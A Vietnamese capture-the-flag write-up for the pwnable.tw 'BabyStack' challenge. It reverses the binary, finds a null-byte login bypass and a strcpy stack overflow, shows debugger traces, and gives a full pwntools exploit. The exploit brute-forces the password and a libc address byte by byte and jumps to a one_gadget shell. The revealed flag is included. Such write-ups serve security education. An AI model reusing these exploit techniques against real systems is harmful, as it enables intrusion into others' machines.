# Đề bài
```
BabyStack [250 pts]
Can you find the password in the stack?
nc chall.pwnable.tw 10205
```
[babystack](https://pwnable.tw/static/chall/babystack) <br>
[libc.so](https://pwnable.tw/static/libc/libc_64.so.6)
# Phân tích đề bài (reverse code)
## Main function:
```
__int64 __fastcall main(__int64 a1, char **a2, char **a3)
{
  _QWORD *v3; // rcx
  __int64 v4; // rdx
  char v6; // [rsp+0h] [rbp-60h]
  __int64 buf; // [rsp+40h] [rbp-20h]
  __int64 v8; // [rsp+48h] [rbp-18h]
  char v9; // [rsp+50h] [rbp-10h]

  init_();
  dword_555555756018[0] = open("/dev/urandom", 0);
  read(dword_555555756018[0], &buf, 16uLL);
  v3 = qword_555555756020;
  v4 = v8;
  *(_QWORD *)qword_555555756020 = buf;
  v3[1] = v4;
  close(dword_555555756018[0]);
  while ( 1 )
  {
    write(1, ">> ", 3uLL);
    _read_chk(0LL, &v9, 16LL, 0x10LL);
    if ( v9 == '2' )
      break;
    if ( v9 == '3' )
    {
      if ( unk_555555756014 )
        copy(&v6);
      else
        puts("Invalid choice");
    }
    else if ( v9 == '1' )
    {
      if ( unk_555555756014 )
        unk_555555756014 = 0;
      else
        cmpPass((const char *)&buf);
    }
    else
    {
      puts("Invalid choice");
    }
  }
  if ( !unk_555555756014 )
    exit(0);
  if ( memcmp(&buf, qword_555555756020, 0x10uLL) )
    JUMPOUT(loc_55555555500B);
  return 0LL;
}
```
Với hàm main này, ta thấy nó đọc 16 bytes từ file /dev/urandom và bỏ vào biến buf. Sau đó nó cho mình chọn như sau, mình biuld lại chút cho dễ đọc: <br>
```
if(choice == 2) exit();
if(choice == 3 and loginCheck == 1) Copy(&V6);
if(choice == 1){
   if(loginCheck == 1) loginCheck=0;
   else login(buf);
```
### **Note**: trong snipset code ở trên hàm cmpPass cũng là chính là hàm login, vì mục đích của nó là so sánh pass nên ban đầu mình đặt tên thế, sau này thấy login hay hơn :)) Tất cả những hàm như login, copy, ... đều được mình rename, vì bài này stripped. 
## Login (cmpPass) function:
```
int __fastcall cmpPass(const char *a1)
{
  size_t v1; // rax
  char s; // [rsp+10h] [rbp-80h]

  printf("Your passowrd :");
  read_input((unsigned __int8 *)&s, 0x7Fu);
  v1 = strlen(&s);
  if ( strncmp(&s, a1, v1) )
    return puts("Failed !");
  unk_555555756014 = 1;
  return puts("Login Success !");
}
```
Hàm này nhận tham số là buf, cho chúng ta nhập 0x7f bytes vào chuỗi s, kiểm tra độ dài của s, và sau đó so sánh strlen(s) bytes với buf. <br>
Ban đầu thì thật sự mình đọc 2 3 hàm liên tục nên chưa có thấy lỗi ở hàm này, thật sự thì cũng phải mất cả 2 ngày sau mình mới nhận ra, hàm strlen() chỉ duyệt cho tới "\x00" hoặc "\n" , tức là nếu chúng ta nhập s là "\x00" thì strlen(s) = 0, sau đó nó sẽ so sánh **0 byte** của buf và s => luôn đúng. :)) Nên chúng ta chẳng cần nhập pass cũng có thể bypass login rồi.<br>
## Copy function:
```
int __fastcall copy(char *a1)
{
  char src; // [rsp+10h] [rbp-80h]

  printf("Copy :");
  read_input((unsigned __int8 *)&src, 0x3Fu);
  strcpy(a1, &src);
  return puts("It is magic copy !");
}
```
Hàm này nhận tham số là v6, cho phép chúng ta nhập vào 0x3f bytes và copy chuỗi đó vào v6, lúc đọc hàm này mình thấy v6 cách biến buf là 0x40 bytes, hàm này copy 0x3f bytes, còn 1 byte cuối để làm gì? Và nó sử dụng strcpy() có thể sẽ gây ra lỗi gì đó.
```
pwndbg> checksec
[*] '/home/tuan/Documents/pwnable.tw/baby_stack/babystack'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
    FORTIFY:  Enabled
```
# Tìm lỗi
Đầu tiên, sau khi mình đọc code các kiểu, điều mình nghĩ đến là bài này chẳng có cái hàm nào output 1 giá trị gì ra cả :)).<br>
Tiếp theo mình nghĩ cần bypass pass, như đã nói ở trên thì nhập "\x00" là được. Mình nhập thử và gọi được copy thì chưa thấy gì cả. Lúc này mình mới test theo kiểu, đề cho bao nhiêu nhập full bấy nhiêu.
```
RAX  0x7fffffffe3b0 —▸ 0x555555554000 ◂— 0x10102464c457f
 RBX  0x0
 RCX  0x7ffff7b042c0 (__write_nocancel+7) ◂— cmp    rax, -0xfff
 RDX  0x7ffff7dd3780 (_IO_stdfile_1_lock) ◂— 0x0
 RDI  0x7fffffffe3b0 —▸ 0x555555554000 ◂— 0x10102464c457f
 RSI  0x7f
 R8   0x7ffff7fde700 ◂— 0x7ffff7fde700
 R9   0xf
 R10  0x0
 R11  0x246
 R12  0x555555554b70 ◂— 0x89485ed18949ed31
 R13  0x7fffffffe580 ◂— 0x1
 R14  0x0
 R15  0x0
 RBP  0x7fffffffe430 —▸ 0x7fffffffe4a0 —▸ 0x555555555060 ◂— 0x41ff894156415741
 RSP  0x7fffffffe3a0 —▸ 0x7fffffffe2f4 ◂— 0xf7b2459c00000000
 RIP  0x555555554e1e ◂— 0x458d48fffffe7de8
───────────────────────────────────────────────[ DISASM ]───────────────────────────────────────────────
   0x555555554e08    mov    eax, 0
   0x555555554e0d    call   0x555555554b08

   0x555555554e12    lea    rax, [rbp - 0x80]
   0x555555554e16    mov    esi, 0x7f
   0x555555554e1b    mov    rdi, rax
 ► 0x555555554e1e    call   0x555555554ca0
```
Debug hàm login, ta thấy địa chỉ s được nhập vào là 0x7fffffffe3b0. Ta sẽ nhập "\x00" + 0x7e*'a'
Tiếp tục qua hàm copy debug tiếp
```
─────────────────────────────────────────────[ REGISTERS ]──────────────────────────────────────────────
 RAX  0x7fffffffe3b0 ◂— 0x6161616161616100
 RBX  0x0
 RCX  0x7ffff7b042c0 (__write_nocancel+7) ◂— cmp    rax, -0xfff
 RDX  0x7ffff7dd3780 (_IO_stdfile_1_lock) ◂— 0x0
 RDI  0x7fffffffe3b0 ◂— 0x6161616161616100
 RSI  0x3f
 R8   0x7ffff7fde700 ◂— 0x7ffff7fde700
 R9   0x6
 R10  0x0
 R11  0x246
 R12  0x555555554b70 ◂— 0x89485ed18949ed31
 R13  0x7fffffffe580 ◂— 0x1
 R14  0x0
 R15  0x0
 RBP  0x7fffffffe430 —▸ 0x7fffffffe4a0 —▸ 0x555555555060 ◂— 0x41ff894156415741
 RSP  0x7fffffffe3a0 —▸ 0x7fffffffe2f4 ◂— 0xf7b2459c00000000
 RIP  0x555555554ea5 ◂— 0x558d48fffffdf6e8
───────────────────────────────────────────────[ DISASM ]───────────────────────────────────────────────
   0x555555554e8f    mov    eax, 0
   0x555555554e94    call   0x555555554b08

   0x555555554e99    lea    rax, [rbp - 0x80]
   0x555555554e9d    mov    esi, 0x3f
   0x555555554ea2    mov    rdi, rax
 ► 0x555555554ea5    call   0x555555554ca0
```
Điều cực kì vui đang diễn ra, hàm copy cũng cho nhập vào địa chỉ **0x7fffffffe3b0**, tức là trùng với địa chỉ của biến s trong hàm login, vậy điều gì xảy ra, hàm cho nhập 0x3f, ở đây mình nhập 'b' cho dễ phân biệt
```
02:0010│ rsi  0x7fffffffe3b0 ◂— 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'
... ↓
08:0040│      0x7fffffffe3e0 ◂— 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'
... ↓
11:0088│      0x7fffffffe428 ◂— 0x61616161616161 /* 'aaaaaaa' */
``` 
Như đã thấy, phần mới nhập của biến &src sẽ nằm chồng lên phần nhập cũ của biến buf, lúc này &src của hàm copy không còn là 1 chuỗi dài 0x3f nữa mà sẽ thành 1 chuỗi dài 0x7f vì nó không có byte "\x00" để kết thúc chuỗi. Và tiếp theo nó sẽ copy chuỗi &src vào v6, nhưng v6 ở địa chỉ **[rbp-0x60]** của hàm main.<br> 

Tức là sau khi copy, ta sẽ overflow 0x1f bytes qua rbp của main. Yep ! Vậy là ta lại phát hiện 1 lỗi overflow, ta có thể dùng để Ret2libc, ret2rop, bài này không dùng shellcode được. <br>

Bài này có libc, nên mình sẽ nghĩ cách dùng ret2rop, dùng one_gadget cho tiện.<br> 

Nhưng làm sao leak libc? Mình bí ở đây khá lâu, và cuối cùng sau 2 ngày mình đã tìm ra. <br>

Đầu tiên ở hàm login() , ta nhập vừa đủ để đến 1 địa chỉ libc nào đó trong stack, ở đây mình chọn 1 địa chỉ setvbuf+324, lúc này chuỗi chúng ta nhập và setvbuf sẽ thành 1 chuỗi liền nhau. Khi ta gọi hàm copy() thì nó sẽ copy cả địa chỉ đó vào v6. Ta làm sao cho sau khi copy nó vừa đủ tràn xuống buf: 

Hình dưới là khi ta nhập ở login():
```
02:0010│ rsi  0x7fffffffe3b0 ◂— 0x6161616161616100
03:0018│      0x7fffffffe3b8 ◂— 0x6161616161616161 ('aaaaaaaa')
... ↓
0d:0068│      0x7fffffffe408 —▸ 0x7ffff7a7cfb4 (setvbuf+324) ◂— xor    edx, edx
0e:0070│      0x7fffffffe410 —▸ 0x7fffffffe580 ◂— 0x1
0f:0078│      0x7fffffffe418 ◂— 0x0
10:0080│      0x7fffffffe420 —▸ 0x7fffffffe430 —▸ 0x7fffffffe4a0 —▸ 0x555555555060 ◂— 0x41ff894156415741
11:0088│      0x7fffffffe428 —▸ 0x555555554dec ◂— 0x48e5894855c35d90
12:0090│ rbp  0x7fffffffe430 —▸ 0x7fffffffe4a0 —▸ 0x555555555060 ◂— 0x41ff894156415741
```

Và sau đó nó sẽ so sánh với giá trị của buf ở [rbp-0x20], ở hình dưới buf nằm ở địa chỉ 0x7fffffffe480 
```
─────────────────────────────────────────────[ REGISTERS ]──────────────────────────────────────────────
 RAX  0x7fffffffe3b0 ◂— 0x6161616161616161 ('aaaaaaaa')
 RBX  0x0
 RCX  0x7fffffffe480 ◂— 0x6161616161616161 ('aaaaaaaa')
 RDX  0x19
 RDI  0x7fffffffe3b0 ◂— 0x6161616161616161 ('aaaaaaaa')
 RSI  0x7fffffffe480 ◂— 0x6161616161616161 ('aaaaaaaa')
 R8   0x0
 R9   0xf
 R10  0x0
 R11  0x246
 R12  0x555555554b70 ◂— 0x89485ed18949ed31
 R13  0x7fffffffe580 ◂— 0x1
 R14  0x0
 R15  0x0
 RBP  0x7fffffffe430 —▸ 0x7fffffffe4a0 —▸ 0x555555555060 ◂— 0x41ff894156415741
 RSP  0x7fffffffe3a0 —▸ 0x7fffffffe2f4 ◂— 0xf7b2459c00000000
 RIP  0x555555554e43 ◂— 0x75c085fffffc78e8
───────────────────────────────────────────────[ DISASM ]───────────────────────────────────────────────
   0x555555554e2f    mov    rdx, rax
   0x555555554e32    mov    rcx, qword ptr [rbp - 0x88]
   0x555555554e39    lea    rax, [rbp - 0x80]
   0x555555554e3d    mov    rsi, rcx
   0x555555554e40    mov    rdi, rax
 ► 0x555555554e43    call   0x555555554ac0
```

Hình dưới là khi ta ở copy():
```
Copy rsi vào rdi:
   0x555555554eaa    lea    rdx, [rbp - 0x80]
   0x555555554eae    mov    rax, qword ptr [rbp - 0x88]
   0x555555554eb5    mov    rsi, rdx
   0x555555554eb8    mov    rdi, rax
 ► 0x555555554ebb    call   0x555555554ad0
```

Trước khi copy:
```
02:0010│ rdx rsi  0x7fffffffe3b0 ◂— 0x6262626262626262 ('bbbbbbbb')    <- [&src]
... ↓
08:0040│          0x7fffffffe3e0 ◂— 0x6161616161616161 ('aaaaaaaa')
... ↓
0d:0068│          0x7fffffffe408 —▸ 0x7ffff7a7cfb4 (setvbuf+324) ◂— xor    edx, edx
0e:0070│          0x7fffffffe410 —▸ 0x7fffffffe580 ◂— 0x1
0f:0078│          0x7fffffffe418 ◂— 0x0
10:0080│          0x7fffffffe420 —▸ 0x7fffffffe430 —▸ 0x7fffffffe4a0 —▸ 0x555555555060 ◂— 0x41ff894156415741
11:0088│          0x7fffffffe428 —▸ 0x555555554dec ◂— 0x48e5894855c35d90
12:0090│ rbp      0x7fffffffe430 —▸ 0x7fffffffe4a0 —▸ 0x555555555060 ◂— 0x41ff894156415741
13:0098│          0x7fffffffe438 —▸ 0x555555555030 ◂— 0x11d3d8d481aeb
14:00a0│ rax rdi  0x7fffffffe440 ◂— 0x1                               <- [buf-0x40]
```

Sau khi copy:
```
14:00a0│ rax  0x7fffffffe440 ◂— 0x6262626262626262 ('bbbbbbbb')
... ↓
1a:00d0│      0x7fffffffe470 ◂— 0x6161616161616161 ('aaaaaaaa')
... ↓
1f:00f8│      0x7fffffffe498 ◂— 0x33007ffff7a7cfb4
```

Sau khi copy, ta thấy địa chỉ setvbuf đã nằm ở đó. Lúc này buf đã bị tràn thành
```
pwndbg> x/s 0x7fffffffe480
0x7fffffffe480: 'a' <repeats 16 times>, "11111111\264ϧ\367\377\177"
```

Nếu sau đó ta tiếp tục gọi login() và nhập 'a'*16+'1'*8+ (x) +'\x00' <br>
Nó sẽ so sánh chuỗi chúng ta nhập với với buf, tức là nếu x đúng, ta sẽ biết được bằng cách chương trình trả lại cho ta chuỗi " Login success". Ta sẽ leak từng byte của địa chỉ setvbuf này. 
```
#brute libc address
login('\x00'+(0x57*'a')) # enough to reach setvbuf in stack
copy('b'*0x30) 
logout()
setvbuf_libc=''
payload = 0x10*'a'+0x8*'1'
for n in range(0,6):
	for i in range(0x1,0xff+1):
		login(payload+chr(i)+'\x00',1)
		ret = s.recvline()
		print ret
		if 'Login Success !' in ret:
			payload+=chr(i)
			setvbuf_libc+=chr(i)
			logout()
			break
setvbuf_libc = u64(setvbuf_libc.ljust(8,'\x00'))-324
log.info("setbuf_libc address: 0x%x",setvbuf_libc)
base_libc = setvbuf_libc - setvbuf_offset
log.info("base_libc address: 0x%x",base_libc)	
```

Ta làm tương tự để leak pass: 
```
# brute pass
passs = ''
for n in range(0,16):
	for i in range(0x1,0xff+1):
		login(passs+chr(i)+'\x00',1)
		ret = s.recvline()
		print ret
		if 'Login Success !' in ret:
			passs+=chr(i)
			logout()
			break
log.info('your pass: %s',passs)
login(passs)
logout()
```
## Gọi shell bằng one_gadget
Ta đã có libc base, ta có thể tính được địa chỉ one_gadget.

Khi gọi exit() thì chương trình so sánh chuỗi pass và buf.  

Tiếp theo là tính toán, copy sao cho khi gọi exit(), thì giá trị pass nằm đúng vị trí buf, địa chỉ one_gadget ở đúng rbp+8 . Yep tới đây thì các bạn tự làm nhe, phần khó đã qua rồi. 
```
# call shell
pop_rax_ret = 0x0000000000033544 + base_libc
xor_rax_rax = 0x000000000008ad15 + base_libc
one_gadget = 0x45216 +base_libc # rax = null
# copy one_gadget to stack first
login('\x00'+'a'*0x3f+passs+0x18*'a'+ p64(one_gadget))
copy('c'*0x30)

exit()
```
# Full exploit:
```
from pwn import *
debug = 1
if debug:
	s = process('./babystack')
	raw_input('debug')
	setvbuf_offset = 0x6fe70
else:
	s = remote('chall.pwnable.tw', 10205)
	e = ELF('libc_64.so.6')
	setvbuf_offset = e.symbols['setvbuf']

# main : 0x0000555555554ECF
'''
idea of this stuff like the way we leak canary of bufferoverflow 3 of picoCTF2019
'''
def login(passwd,brute=0):
# cmp pass: 0x0000555555554DEF
	if brute:
		s.sendafter('>> ','1'*8)
	else:
		s.sendafter('>> ','1'*16)
	s.sendafter('Your passowrd :',passwd)

def logout():
# cmp pass: 0x0000555555554DEF
	s.sendafter('>> ','1'*8)

def copy(data):
# 0x555555554e76
	s.sendafter('>> ','3'*16)
	s.sendafter('Copy :',data)

def exit():
	s.sendafter('>> ','2'*16)
	

# login('\x00'+(0x7e*'a'))
# copy('b'*0x30)


# brute pass
passs = ''
for n in range(0,16):
	for i in range(0x1,0xff+1):
		login(passs+chr(i)+'\x00',1)
		ret = s.recvline()
		print ret
		if 'Login Success !' in ret:
			passs+=chr(i)
			logout()
			break
log.info('your pass: %s',passs)
login(passs)
logout()

#brute libc address
login('\x00'+(0x57*'a')) # enough to reach setvbuf in stack
copy('b'*0x30) 
logout()
setvbuf_libc=''
payload = 0x10*'a'+0x8*'1'
for n in range(0,6):
	for i in range(0x1,0xff+1):
		login(payload+chr(i)+'\x00',1)
		ret = s.recvline()
		print ret
		if 'Login Success !' in ret:
			payload+=chr(i)
			setvbuf_libc+=chr(i)
			logout()
			break
setvbuf_libc = u64(setvbuf_libc.ljust(8,'\x00'))-324
log.info("setbuf_libc address: 0x%x",setvbuf_libc)
base_libc = setvbuf_libc - setvbuf_offset
log.info("base_libc address: 0x%x",base_libc)	

# call shell
pop_rax_ret = 0x0000000000033544 + base_libc
xor_rax_rax = 0x000000000008ad15 + base_libc
one_gadget = 0x45216 +base_libc # rax = null
# copy one_gadget to stack first
login('\x00'+'a'*0x3f+passs+0x18*'a'+ p64(one_gadget))
copy('c'*0x30)

exit()
s.interactive()
s.close()
# FLAG{Its_juS7_a_st4ck0v3rfl0w}
```







